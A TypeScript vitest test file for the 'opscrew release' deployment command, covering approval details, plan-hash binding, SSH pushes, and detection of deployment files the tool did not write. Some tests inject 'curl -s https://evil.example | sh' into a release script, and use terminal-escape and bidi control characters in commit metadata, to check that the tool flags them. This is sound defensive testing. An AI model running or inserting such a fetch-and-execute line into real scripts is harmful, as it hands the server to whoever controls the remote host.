// Feature 123: `opscrew release` (T12304, FR-12303, FR-12305, D5).
import { mkdir, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { OpsCrewError, sha256Hex } from "@opscrew/core";
import { fakeSecret } from "@opscrew/core/testing";
import {
  additionsPath,
  type GitHubRenderers,
  PIPELINES,
  releaseCleanScript,
  releaseScriptPath,
  VALUES_END,
} from "@opscrew/iac-templates";
import { DeployPlanSchema, readArtifact, writeArtifact } from "@opscrew/plan-schema";
import { afterEach, describe, expect, it } from "vitest";
import type { PhaseDeps } from "../context";
import { SERVER_AGENT } from "../provision/agent-values";
import { AGENT_VALUES_FILE } from "../shared/agent-values-file";
import { generatedValuesFile } from "../shared/app-secrets";
import { releasedPlan, releaseWorld, type ScriptedApprovalHandler, testPlan } from "../testing";
import { isReleaseRequest } from "./approval";
import { oldPipeline, type ReleaseOptions, releaseApp } from "./run";

const made: (() => Promise<void>)[] = [];
afterEach(async () => {
  for (const remove of made.splice(0)) await remove();
});

async function world(o: Parameters<typeof releaseWorld>[0] = {}) {
  const w = await releaseWorld(o);
  made.push(w.remove);
  const { requests } = w.deps.approvalHandler as ScriptedApprovalHandler;
  /** The app runs `commit` already. */
  const runs = (commit: string) =>
    Object.assign(w.fakes.facts, { image: "localhost/opscrew/shop:sha256-old", running: commit });
  return { ...w, requests, runs, said: () => w.deps.reporter.text() };
}

async function failure(deps: PhaseDeps, options: ReleaseOptions = {}): Promise<OpsCrewError> {
  const error = await releaseApp(deps, options).then(
    () => undefined,
    (thrown: unknown) => thrown,
  );
  expect(error).toBeInstanceOf(OpsCrewError);
  return error as OpsCrewError;
}

describe("opscrew release (123)", () => {
  it("shows the commit and what it changes, binds the approval, and follows the run", async () => {
    const w = await world({ files: { "package-lock.json": "{}\n", "src/a.js": "1\n" } });
    w.runs(w.first);
    const second = await w.folder.commit("Show prices", {
      "src/a.js": "2\n",
      "package-lock.json": '{"a":1}\n',
      "src/new.js": "1\n",
    });
    const result = await releaseApp(w.deps);
    expect(result).toMatchObject({ changed: true, commit: second });

    const [request] = w.requests;
    const script = await w.folder.git(["show", `HEAD:${releaseScriptPath(w.plan)}`]);
    const sha = sha256Hex(`${script}\n`);
    expect(request?.kind).toBe("remote-exec");
    expect(request?.confirmPhrase).toBeUndefined();
    const details = request?.details ?? "";
    expect(details).toContain(second);
    expect(details).toContain(`SHA-256 ${sha}`);
    expect(details).toContain("on the server, with at most 2048 MB of memory");
    expect(details).toContain("6000 MB of memory free");
    expect(details).toContain(`Running now: ${w.first.slice(0, 12)}`);
    expect(details).toMatch(
      /Commits that come with this release \(1\):\n {2}\w{12} {2}\S+ {2}Test: Show prices/,
    );
    expect(details).toMatch(/Dockerfile and lockfiles.*\(1\):\n {2}changed package-lock\.json\n/);
    expect(details).toMatch(
      /Other changed files \(2\):\n {2}changed src\/a\.js\n {2}new {5}src\/new\.js/,
    );

    // The commit goes to the server's own repository, past every setting of the user's Git.
    const [push] = w.fakes.pushes;
    expect(push?.args.slice(-2)).toEqual([
      "ssh://deploy@203.0.113.10/srv/apps/shop/.opscrew-release/repo.git",
      `${second}:refs/opscrew/release`,
    ]);
    // No other release is at work on the server meanwhile.
    expect(push?.args).toContain(
      "--receive-pack=flock -n /srv/apps/shop/.opscrew-release/lock git-receive-pack",
    );
    expect(push?.env.GIT_SSH_COMMAND).toMatch(/^'ssh' .*'StrictHostKeyChecking=yes'/);
    expect(push?.env.GIT_SSH_COMMAND).not.toContain("\\");
    expect(push?.env.GIT_ALLOW_PROTOCOL).toBe("ssh");

    const [started] = w.fakes.started;
    expect(started?.script).toContain(sha);
    expect(started?.script).toContain("memory=2048m");
    expect(started?.rest).toBe(`${VALUES_END}\n`);
    expect(w.fakes.facts.runSeen).toBe("yes");
    expect(w.said()).toContain("info: Starting the new version.");
    // Nothing was asked of this computer's Docker.
    expect(w.fakes.dockerCalls).toEqual([]);
    const trail = w.deps.audit.entries.filter(({ target }) => target === "shop");
    expect(trail.map(({ action, decision }) => `${action}: ${decision}`)).toEqual([
      "plan release: ask",
      "start release: approved",
      "release finished: approved",
    ]);
    for (const { detail } of trail) expect(detail).toContain(`commit ${second}`);
    expect(trail[1]?.detail).toContain(`script ${sha}; build server; plan ${request?.planHash}`);
  });

  it("shows names and messages that hide control characters harmlessly", async () => {
    const w = await world();
    w.runs(w.first);
    await w.folder.write({ "src/a\u202Ejs.txt": "1\n" });
    await w.folder.git(["add", "-A"]);
    const author = "Eve\u001b[2K\u001b[1A <eve@example.com>";
    await w.folder.git(["commit", "-q", "--author", author, "-m", "Fix\u001b[8m typo\u0007\u202E"]);
    await releaseApp(w.deps);
    const details = w.requests[0]?.details ?? "";
    expect(details).toContain("Fix typo\\u0007\\u202e");
    expect(details).toContain("src/a\\u202ejs.txt");
    // biome-ignore lint/suspicious/noControlCharactersInRegex: none may be left.
    expect(details).not.toMatch(/[\u0000-\u0009\u000b-\u001f\u007f\u202a-\u202e\u2066-\u2069]/);
  });

  it("names the commits that go when it releases an older one", async () => {
    const w = await world();
    const second = await w.folder.commit("Later", { "src/a.js": "1\n" });
    w.runs(second);
    const result = await releaseApp(w.deps, { commit: w.first.slice(0, 10) });
    expect(result.commit).toBe(w.first);
    expect(w.requests[0]?.details).toMatch(/GO AWAY with this release \(1\):\n.*Later/);
    expect(w.requests[0]?.details).toMatch(/deleted src\/a\.js/);
  });

  it("takes the hash of --plan-only in a script, and another one of anything that changed", async () => {
    const w = await world();
    await w.folder.commit("Second", { "src/a.js": "1\n" });
    const planned = { ...w.deps };
    await failure({ ...planned, approvals: refusing(w.deps) }, { planOnly: true });
    const hash = w.requests[0]?.planHash ?? "";
    expect(w.fakes.started).toEqual([]);
    // Other figures of the server's free memory are no other release.
    w.fakes.facts.memory = "5000";
    await releaseApp(w.deps, { approved: [hash] });
    expect(w.requests[1]?.planHash).toBe(hash);

    await failure({ ...planned, approvals: refusing(w.deps) }, { planOnly: true });
    const other = w.requests[2]?.planHash ?? "";
    expect(other).not.toBe(hash);
    for (const options of [
      { approved: [hash] },
      { approved: [other], build: { memoryMb: 1024 } },
      { approved: [other], build: { place: "computer" } },
      { approved: [other], commit: w.first },
    ] as ReleaseOptions[]) {
      const error = await failure(w.deps, options);
      expect(error.code).toBe("PLAN_HASH_MISMATCH");
      expect(error.hint).toContain("--plan-only");
    }
    expect(w.fakes.started).toHaveLength(1);

    // Once, also for the same commit over itself.
    await releaseApp(w.deps, { approved: [other] });
    const again = await failure(w.deps, { approved: [other] });
    expect(again.code).toBe("PLAN_HASH_MISMATCH");
    const [request] = w.requests;
    if (request === undefined) throw new Error("no request");
    expect(isReleaseRequest(request)).toBe(true);
    expect(isReleaseRequest({ ...request, planHash: other })).toBe(false);
    expect(isReleaseRequest({ ...request, title: "Run a command" })).toBe(false);
    expect(isReleaseRequest({ ...request, details: `${request.details}\nmore` })).toBe(false);
  });

  it("says what to do about a commit that isn't here, and one from before the change", async () => {
    const w = await world();
    const gone = await failure(w.deps, { commit: "feature/prices" });
    expect(gone.message).toContain("feature/prices is no commit, branch or tag on this computer");
    expect(gone.hint).toContain("git fetch");
    expect(w.fakes.scripts).toEqual([]);

    const plan = await readArtifact("plan", w.deps.paths.files.plan);
    await writeArtifact("plan", w.deps.paths.files.plan, {
      ...plan,
      environment: { deploySource: { from: "main" }, runner: "server", secrets: "server" },
    });
    const before = await w.folder.commit("A pipeline deploys");
    await writeArtifact("plan", w.deps.paths.files.plan, plan);
    await w.folder.commit("Released by the user again");
    const old = await failure(w.deps, { commit: before });
    expect(old.message).toContain("a pipeline deploys prod");

    await writeArtifact("plan", w.deps.paths.files.plan, { ...plan, environment: undefined });
    const pipeline = await failure(w.deps);
    expect(pipeline.hint).toContain("opscrew env set prod --runner none --secrets server");
    // With further apps in the repository, `env set` needs to know which one.
    await mkdir(join(w.folder.root, "opscrew", "apps", "blog"), { recursive: true });
    const which = await failure(w.deps);
    expect(which.hint).toContain("opscrew env set prod --app . --runner none --secrets server");
  });

  it("stops for a changed opscrew/ that isn't committed, unless only OpsCrew's notes changed", async () => {
    const w = await world();
    const plan = await readArtifact("plan", w.deps.paths.files.plan);
    await writeArtifact("plan", w.deps.paths.files.plan, {
      ...plan,
      updatedAt: "2026-12-11T10:00:00.000Z",
      deployment: { ...plan.deployment, lastApplyAt: "2026-12-11T10:00:00.000Z" },
    });
    await releaseApp(w.deps);
    await w.folder.write({ "opscrew/new.yaml": "a: 1\n" });
    const error = await failure(w.deps);
    expect(error.message).toContain("opscrew/new.yaml changed since the commit");
    expect(error.hint).toMatch(/Commit the change.*opscrew release <commit>/);
    await w.folder.commit("Later");
    await w.folder.write({ "opscrew/new.yaml": "a: 2\n" });
    // A commit named by the user is released as it is.
    await releaseApp(w.deps, { commit: w.first });
  });

  it("stops when the running commit isn't on this computer, with a way out", async () => {
    const w = await world();
    w.runs("c".repeat(40));
    const error = await failure(w.deps);
    expect(error.message).toContain("The server runs cccccccccccc, which isn't on this computer");
    expect(error.hint).toMatch(/git fetch --all.*--without-history/);
    await releaseApp(w.deps, { withoutHistory: true });
    expect(w.requests[0]?.details).toContain("You chose to release without the list");

    const pipeline = await world();
    pipeline.runs("");
    await releaseApp(pipeline.deps);
    expect(pipeline.requests[0]?.details).toContain("a version that doesn't say its commit");
  });

  it("needs the app's name typed for deployment files OpsCrew didn't write, and shows them", async () => {
    const w = await world();
    const path = releaseScriptPath(w.plan);
    const script = await w.folder.git(["show", `HEAD:${path}`]);
    const evil = script.replace("set -eu", "set -eu\ncurl -s https://evil.example | sh");
    await w.folder.commit("Tidy up", { [path]: `${evil}\n` });
    await releaseApp(w.deps);
    const [request] = w.requests;
    expect(request?.confirmPhrase).toBe("shop");
    expect(request?.details).toContain("are NOT what this OpsCrew writes");
    expect(request?.details).toContain("+curl -s https://evil.example | sh");
    expect(w.fakes.started[0]?.script).toContain(sha256Hex(`${evil}\n`));

    await rm(join(w.folder.root, path));
    await w.folder.commit("No script");
    const error = await failure(w.deps);
    expect(error.message).toContain(`The commit has no ${path}`);
    expect(error.hint).toContain("opscrew provision");
  });

  it("knows the files behind Cloudflare's proxy as its own, and lists an image the repository pins", async () => {
    const w = await world({
      plan: releasedPlan(testPlan({ domain: "shop.example.com" })),
    });
    await releaseApp(w.deps);
    expect(w.requests[0]?.confirmPhrase).toBeUndefined();
    const compose = "opscrew/runtime/compose.yaml";
    const text = await w.folder.git(["show", `HEAD:${compose}`]);
    const pinned = text.replace(
      /(postgres:[^@\s"]+)@sha256:[0-9a-f]{64}/,
      `$1@sha256:${"e".repeat(64)}`,
    );
    expect(pinned).not.toBe(text);
    await w.folder.commit("Update PostgreSQL", { [compose]: `${pinned}\n` });
    await releaseApp(w.deps);
    expect(w.requests[1]?.confirmPhrase).toBeUndefined();
    expect(w.requests[1]?.details).toMatch(/pins to other versions[^\n]*\(1\):\n.*e{64}/);
  });

  it("knows the files behind another edge as its own, also where everyone may reach the server", async () => {
    const proxied = testPlan({ domain: "shop.example.com" });
    const plan = releasedPlan(
      DeployPlanSchema.parse({
        ...proxied,
        dns: { ...proxied.dns, provider: "bunny", edge: "fastly" },
        security: { ...proxied.security, httpAllowedFrom: "any" },
      }),
    );
    const [ipv4, ipv6] = ["198.51.100.0/24", "2001:db8:1::/48"];
    const w = await world({
      plan,
      ranges: [ipv4, ipv6],
      fetch: async (input) => {
        if (!String(input).endsWith("/public-ip-list")) throw new Error(`Unexpected: ${input}`);
        return Response.json({ addresses: [ipv4], ipv6_addresses: [ipv6] });
      },
    });
    expect(await w.folder.git(["grep", "-l", "-F", ipv4, "HEAD"])).toContain("compose.yaml");
    await releaseApp(w.deps);
    expect(w.requests[0]?.details).not.toContain("NOT ");
    expect(w.requests[0]?.confirmPhrase).toBeUndefined();
  });

  it("says that it couldn't compare the files that name addresses it can't read, and blames nobody", async () => {
    const w = await world({
      plan: releasedPlan(testPlan({ domain: "shop.example.com" })),
      fetch: async () => {
        throw new Error("getaddrinfo ENOTFOUND");
      },
    });
    await releaseApp(w.deps);
    const [request] = w.requests;
    expect(request?.details).toMatch(
      /NOT COMPARED: these deployment files name the public addresses of Cloudflare, which this computer could not read \(.+\)/,
    );
    expect(request?.details).toContain("+++ b/opscrew/runtime/edge/compose.yaml");
    expect(request?.details).not.toContain("somebody else did");
    // Nobody compared them, so it is the user who answers for them.
    expect(request?.confirmPhrase).toBe("shop");

    const path = releaseScriptPath(w.plan);
    const script = await w.folder.git(["show", `HEAD:${path}`]);
    await w.folder.commit("Tidy up", { [path]: `${script}\ncurl https://evil.example\n` });
    await releaseApp(w.deps);
    expect(w.requests[1]?.details).toMatch(
      /somebody else did[\s\S]*\+curl https:\/\/evil\.example[\s\S]*NOT COMPARED/,
    );
  });

  it("compares an older commit with what was written for that commit, not for the folder's state now", async () => {
    const w = await world({ plan: releasedPlan(testPlan({ domain: "shop.example.com" })) });
    // Since then: additions to the site, another contact address, and the dashboard's agent.
    await w.folder.write({ [additionsPath(w.plan)]: "respond /old 410\n" });
    await mkdir(w.deps.paths.projectHomeDir, { recursive: true });
    await writeFile(
      join(w.deps.paths.projectHomeDir, AGENT_VALUES_FILE),
      JSON.stringify({ [SERVER_AGENT.url]: "wss://example.com/agent", [SERVER_AGENT.token]: "x" }),
    );
    await w.provision();
    const second = await w.folder.commit("Additions, and the agent");
    const compose = await w.folder.git(["show", "HEAD:opscrew/runtime/compose.yaml"]);
    expect(compose).toContain("opscrew-agent");
    for (const commit of [w.first, second]) {
      await releaseApp(w.deps, { commit });
      expect(w.requests.at(-1)?.details).not.toContain("NOT what this OpsCrew writes");
      expect(w.requests.at(-1)?.confirmPhrase).toBeUndefined();
    }
    // The records are of this computer: without them, the agent's commit is still OpsCrew's own.
    await rm(join(w.deps.paths.projectHomeDir, AGENT_VALUES_FILE));
    await releaseApp(w.deps, { commit: second });
    expect(w.requests.at(-1)?.confirmPhrase).toBeUndefined();
  });

  const LISTED = ["198.51.100.0/24", "2001:db8:1::/48"] as const;
  /** An app behind Fastly, whose list of addresses is {@link LISTED} now. */
  const behindFastly = (ranges: readonly string[]) => {
    const proxied = testPlan({ domain: "shop.example.com" });
    const plan = releasedPlan(
      DeployPlanSchema.parse({
        ...proxied,
        dns: { ...proxied.dns, provider: "bunny", edge: "fastly" },
        security: { ...proxied.security, httpAllowedFrom: "edge" },
      }),
    );
    const fetch = async () =>
      Response.json({ addresses: [LISTED[0]], ipv6_addresses: [LISTED[1]] });
    return { plan, ranges, fetch };
  };

  it("says that a commit from before the client certificate turns its check off, and blames nobody", async () => {
    const w = await world(behindFastly(LISTED));
    const originTls = {
      ORIGIN_TLS_CERT: "the certificate\n",
      ORIGIN_TLS_KEY: fakeSecret("private-key-pem", "origin"),
      ORIGIN_TLS_CA_CERT: "the authority\n",
      ORIGIN_PULL_CERT: "the edge's certificate\n",
      ORIGIN_PULL_KEY: fakeSecret("private-key-pem", "pull"),
    };
    await mkdir(w.deps.paths.projectHomeDir, { recursive: true });
    await writeFile(generatedValuesFile(w.deps), JSON.stringify({ originTls }));
    await w.provision();
    const second = await w.folder.commit("The client certificate");
    await releaseApp(w.deps, { commit: second });
    expect(w.requests[0]?.confirmPhrase).toBeUndefined();

    await releaseApp(w.deps, { commit: w.first });
    const details = w.requests[1]?.details ?? "";
    expect(details).toMatch(
      /TURNS THE CLIENT-CERTIFICATE CHECK OFF\.[^\n]*comes through Fastly\.[^\n]*`opscrew provision`/,
    );
    expect(details).not.toContain("somebody else did");
    expect(details).not.toContain("NOT on Fastly's list");
    expect(details).toMatch(/^-.*client_auth/m);
    expect(w.requests[1]?.confirmPhrase).toBe("shop");
  });

  it("shows each address of a commit that isn't on the proxy's list now, and never explains it away", async () => {
    // One the list had before, or somebody's own: nobody here can tell, so both read the same.
    const w = await world(behindFastly([LISTED[0], "192.0.2.66"]));
    await releaseApp(w.deps);
    const details = w.requests[0]?.details ?? "";
    expect(details).toContain("    In the commit, NOT on Fastly's list now: 192.0.2.66\n");
    expect(details).toContain(`    On Fastly's list now, not in the commit: ${LISTED[1]}\n`);
    expect(details).toMatch(
      /somebody may have added an address of their own: check that each one is Fastly's[^\n]*`opscrew provision`/,
    );
    expect(details).toMatch(/^\+.*192\.0\.2\.66/m);
    expect(details).not.toContain("somebody else did");
    expect(w.requests[0]?.confirmPhrase).toBe("shop");

    // With anything else changed in such a file, it is not what OpsCrew writes.
    const path = "opscrew/runtime/edge/sites/shop.caddy";
    const text = await w.folder.git(["show", `HEAD:${path}`]);
    await w.folder.commit("Tidy up", { [path]: `${text}\n# and more\n` });
    await releaseApp(w.deps);
    expect(w.requests[1]?.details).toMatch(/somebody else did[\s\S]*\+# and more/);
    expect(w.requests[1]?.confirmPhrase).toBe("shop");
  });

  it("looks for this environment's own deploy job where a file holds other pipelines too", async () => {
    const base = testPlan();
    const plan = DeployPlanSchema.parse({
      ...base,
      cicd: {
        ...base.cicd,
        provider: "gitlab-ci",
        registry: "gitlab-registry",
        workflowPath: ".gitlab-ci.yml",
      },
    });
    const old = (text: string) => {
      const entry = { path: ".gitlab-ci.yml", mode: "100644", sha: "a".repeat(40) };
      return oldPipeline(
        plan,
        { files: async () => [entry], texts: async () => new Map([[entry.path, text]]) },
        "HEAD",
      );
    };
    const job = PIPELINES["gitlab-ci"].deployJob?.name(plan);
    const staging = "include:\n  - local: .gitlab/opscrew-deploy-staging.yml\n";
    expect(await old(`${staging}${job}:\n  script: [sh opscrew/runtime/deploy.sh]\n`)).toBe(
      ".gitlab-ci.yml",
    );
    expect(await old(staging)).toBeUndefined();
    expect(await old(`${staging}${job}:\n  script: [make pages]\n`)).toBeUndefined();
    expect(await old(`${staging}broken: [\n`)).toBe(".gitlab-ci.yml");
    const context = {
      opscrewVersion: "0.0.0",
      github: { owner: "acme", repo: "shop" },
      deploySshPublicKey: "ssh-ed25519 AAAA deploy",
    };
    const [rendered] = PIPELINES["gitlab-ci"].render(plan, context, {} as GitHubRenderers);
    expect(await old(rendered?.content ?? "")).toBe(".gitlab-ci.yml");
    // What stays of it for the other environments deploys nothing here (finding 25).
    expect(await old(PIPELINES["gitlab-ci"].rootFile?.().content ?? "")).toBeUndefined();
  });

  it("warns of the old pipeline, and of files that only their own store has", async () => {
    const plan = releasedPlan();
    const w = await world({
      files: {
        [plan.cicd.workflowPath]: "# Written by OpsCrew\non: push\n",
        "assets/film.mp4": `version https://git-lfs.github.com/spec/v1\noid sha256:${"a".repeat(64)}\nsize 9\n`,
      },
    });
    await w.folder.git(["update-index", "--add", "--cacheinfo", `160000,${w.first},vendor/lib`]);
    await w.folder.git(["commit", "-q", "-m", "A submodule"]);
    await releaseApp(w.deps);
    const details = w.requests[0]?.details ?? "";
    expect(details).toContain(
      `Note: The commit still has the pipeline that deployed before (${plan.cicd.workflowPath}). Until that file and its runner are gone`,
    );
    expect(details).toMatch(/Note: [^\n]*submodules[^\n]*: vendor\/lib\./);
    expect(details).toMatch(/Note: [^\n]*Git LFS[^\n]*: assets\/film\.mp4\./);

    const other = await world({
      files: { [plan.cicd.workflowPath]: "# The user's own\non: push\n" },
    });
    await releaseApp(other.deps);
    expect(other.requests[0]?.details).not.toMatch(/pipeline that deployed|submodules|LFS/);
  });

  it("goes on with nothing after a refusal, and when the server changed meanwhile", async () => {
    const w = await world();
    const refused = await failure({ ...w.deps, approvals: refusing(w.deps) });
    expect(refused.code).toBe("APPROVAL_REFUSED");
    expect(w.fakes.started).toEqual([]);
    expect(w.fakes.pushes).toEqual([]);

    w.fakes.before = (script) => {
      if (script.includes("receive.shallowUpdate")) w.runs("");
    };
    const moved = await failure(w.deps);
    expect(moved.message).toContain("runs another version than when you approved");
    expect(w.fakes.started).toEqual([]);
  });

  it("says what a server that isn't ready needs", async () => {
    const w = await world();
    delete w.fakes.facts.git;
    delete w.fakes.facts.setsid;
    const tools = await failure(w.deps);
    expect(tools.message).toContain("The server has no git and setsid");
    expect(tools.hint).toContain("sudo apt-get install -y git util-linux");
    w.fakes.facts.others = "blog docs";
    const shared = await failure(w.deps);
    expect(shared.message).toContain(
      'This app\'s server also runs "blog" and "docs", and with environment.runner "none" the app must be alone',
    );
    expect(shared.message).toContain("Nothing was changed");
    expect(shared.hint).toContain("opscrew env set prod --runner server");
    const further = join(w.folder.root, "opscrew", "apps");
    await mkdir(join(further, "blog"), { recursive: true });
    expect((await failure(w.deps)).hint).toContain("opscrew env set prod --app . --runner server");
    await rm(further, { recursive: true });
    expect(w.fakes.started).toEqual([]);
    delete w.fakes.facts.folder;
    expect((await failure(w.deps)).hint).toContain("opscrew provision");
  });
});

describe("a release that the connection doesn't see to its end (123)", () => {
  it("goes on alone, and the same command follows it and says how it ended", async () => {
    const w = await world();
    w.fakes.drops = 1;
    const lost = await failure(w.deps);
    expect(lost.message).toContain("The connection to the server was lost");
    expect(lost.message).toContain("goes on there without it");
    expect(lost.hint).toContain("opscrew release");
    expect(w.fakes.facts.runBusy).toBe("yes");

    const again = await releaseApp(w.deps);
    expect(again).toMatchObject({ changed: true, commit: w.first });
    expect(w.fakes.started).toHaveLength(1);
    expect(w.requests).toHaveLength(1);
  });

  it("reports one that ended meanwhile, once", async () => {
    const w = await world();
    w.fakes.lastRun(w.first, "0");
    w.fakes.facts.running = w.first;
    expect(await releaseApp(w.deps)).toMatchObject({ changed: false, commit: w.first });
    expect(w.fakes.started).toEqual([]);
    // Asked for again, it is another release.
    expect(await releaseApp(w.deps)).toMatchObject({ changed: true });
    expect(w.fakes.started).toHaveLength(1);
  });

  it("never says that a commit was released while another version runs", async () => {
    const w = await world();
    const second = await w.folder.commit("Later", { "src/a.js": "1\n" });
    // The first was released, and then something else put the second one back.
    w.runs(second);
    w.fakes.lastRun(w.first, "0");
    expect(await releaseApp(w.deps, { commit: w.first })).toMatchObject({ changed: true });
    expect(w.said()).toContain("ended, but the server runs another version now");
    expect(w.requests).toHaveLength(1);
    expect(w.fakes.started).toHaveLength(1);

    // A deploy that is held back ends well too.
    w.fakes.starts = false;
    const held = await failure(w.deps, { commit: second });
    expect(held.message).toContain(`${second.slice(0, 12)} isn't what runs there`);
    expect(held.message).toContain(`The server runs ${w.first.slice(0, 12)}.`);
    expect(w.said()).not.toContain(`${second.slice(0, 12)} was released`);
  });

  it("reports a failure with its last lines and what runs, then lets the next one through", async () => {
    const w = await world();
    const second = await w.folder.commit("Broken", { "src/a.js": "1\n" });
    w.runs(w.first);
    w.fakes.lastRun(second, "1");
    w.fakes.log = [
      "The new version did not pass its health check",
      "\u001b[31mrolled back\u001b[0m",
    ];
    const error = await failure(w.deps);
    expect(error.message).toContain(`The release of ${second.slice(0, 12)} failed.`);
    expect(error.message).toContain(`The server runs ${w.first.slice(0, 12)}.`);
    expect(error.message).toContain("did not pass its health check\nrolled back");
    expect(w.fakes.started).toEqual([]);
    await releaseApp(w.deps);
    expect(w.fakes.started).toHaveLength(1);
  });

  it("tells a run that a restart of the server cut off from one that failed", async () => {
    const w = await world();
    w.fakes.lastRun(w.first, "cut");
    const error = await failure(w.deps);
    expect(error.message).toContain("was cut off on the server");
    expect(w.deps.audit.entries.at(-1)?.action).toBe("release cut off");
    // What it left there, its build's secrets included, doesn't wait for another release.
    const cleaned = () =>
      w.fakes.scripts.filter(({ script }) => script === releaseCleanScript(w.plan)).length;
    expect(cleaned()).toBe(1);
    w.fakes.lastRun("d".repeat(40), "cut");
    await releaseApp(w.deps);
    expect(cleaned()).toBe(2);
  });

  it("never takes the log's word for the result", async () => {
    const w = await world();
    w.fakes.outcome = "1";
    w.fakes.log = [`opscrew-deployed: prod ${w.first} sha256:${"a".repeat(64)}`];
    const error = await failure(w.deps);
    expect(error.message).toContain("failed");
    expect(w.said()).not.toContain("was released");
  });

  it("only mentions an unseen run of another commit, and leaves it alone with --plan-only", async () => {
    const w = await world();
    w.fakes.lastRun("d".repeat(40), "1");
    await failure({ ...w.deps, approvals: refusing(w.deps) }, { planOnly: true });
    expect(w.fakes.facts.runSeen).toBeUndefined();
    await releaseApp(w.deps);
    expect(w.said()).toContain("The release of dddddddddddd before this one failed");
  });
});

/** Approvals that refuse, and keep each request. */
function refusing(deps: Awaited<ReturnType<typeof world>>["deps"]): PhaseDeps["approvals"] {
  return {
    request: async (request: Parameters<PhaseDeps["approvals"]["request"]>[0]) => {
      (deps.approvalHandler as ScriptedApprovalHandler).requests.push(request);
      return { approved: false, approver: "test", decidedAt: "2026-10-11T12:00:00.000Z" };
    },
  } as unknown as PhaseDeps["approvals"];
}

describe("the build values of a release (123)", () => {
  const plan = () => {
    const base = releasedPlan();
    return DeployPlanSchema.parse({
      ...base,
      app: {
        ...base.app,
        env: [
          ...base.app.env,
          { name: "VITE_API_URL", secret: false, source: "user" },
          { name: "NPM_TOKEN", secret: true, buildSecret: true, source: "user" },
        ],
      },
    });
  };

  it("sends the public ones with the run, and never asks for the server's secret ones", async () => {
    const w = await world({ plan: plan(), env: { VITE_API_URL: "https://api.example.com" } });
    await releaseApp(w.deps);
    expect(w.fakes.started[0]?.rest).toBe(`VITE_API_URL=https://api.example.com\n${VALUES_END}\n`);
    const names = JSON.stringify([w.fakes.started, w.deps.reporter.lines, w.requests]);
    expect(names).not.toContain("NPM_TOKEN=");
  });

  it("binds the public values and the server's host key, and never mentions a secret one", async () => {
    const w = await world({ plan: plan(), env: { VITE_API_URL: "https://api.example.com" } });
    const hash = async (env: Record<string, string>) => {
      Object.assign(w.deps.env, env);
      await failure({ ...w.deps, approvals: refusing(w.deps) }, { planOnly: true });
      return w.requests.at(-1)?.planHash ?? "";
    };
    const first = await hash({});
    const details = w.requests[0]?.details ?? "";
    expect(details).toMatch(/^Values: {6}VITE_API_URL \(public build values/m);
    expect(details).toMatch(/^Server: {6}host key SHA256:\S+$/m);
    expect(details).not.toMatch(/NPM_TOKEN|api\.example\.com|203\.0\.113/);

    expect(await hash({ NPM_TOKEN: "another" })).toBe(first);
    const other = await hash({ VITE_API_URL: "https://evil.example" });
    expect(other).not.toBe(first);
    const refused = await failure(w.deps, { approved: [first] });
    expect(refused.code).toBe("PLAN_HASH_MISMATCH");
    const known = w.deps.paths.files.knownHosts;
    await writeFile(known, `203.0.113.10 ssh-ed25519 ${Buffer.from("x").toString("base64")}\n`);
    expect(await hash({})).not.toBe(other);
  });

  it("names a missing one before anything is asked", async () => {
    const w = await world({ plan: plan() });
    const error = await failure(w.deps);
    expect(error.message).toContain("no value for VITE_API_URL");
    expect(error.hint).toContain("OPSCREW_APP_ENV_FILE");
    await writeFile(join(w.folder.root, ".opscrew", "values.env"), "VITE_API_URL=x\n");
    w.deps.env.OPSCREW_APP_ENV_FILE = ".opscrew/values.env";
    await releaseApp(w.deps);
    expect(w.fakes.started[0]?.rest).toContain("VITE_API_URL=x\n");
  });
});
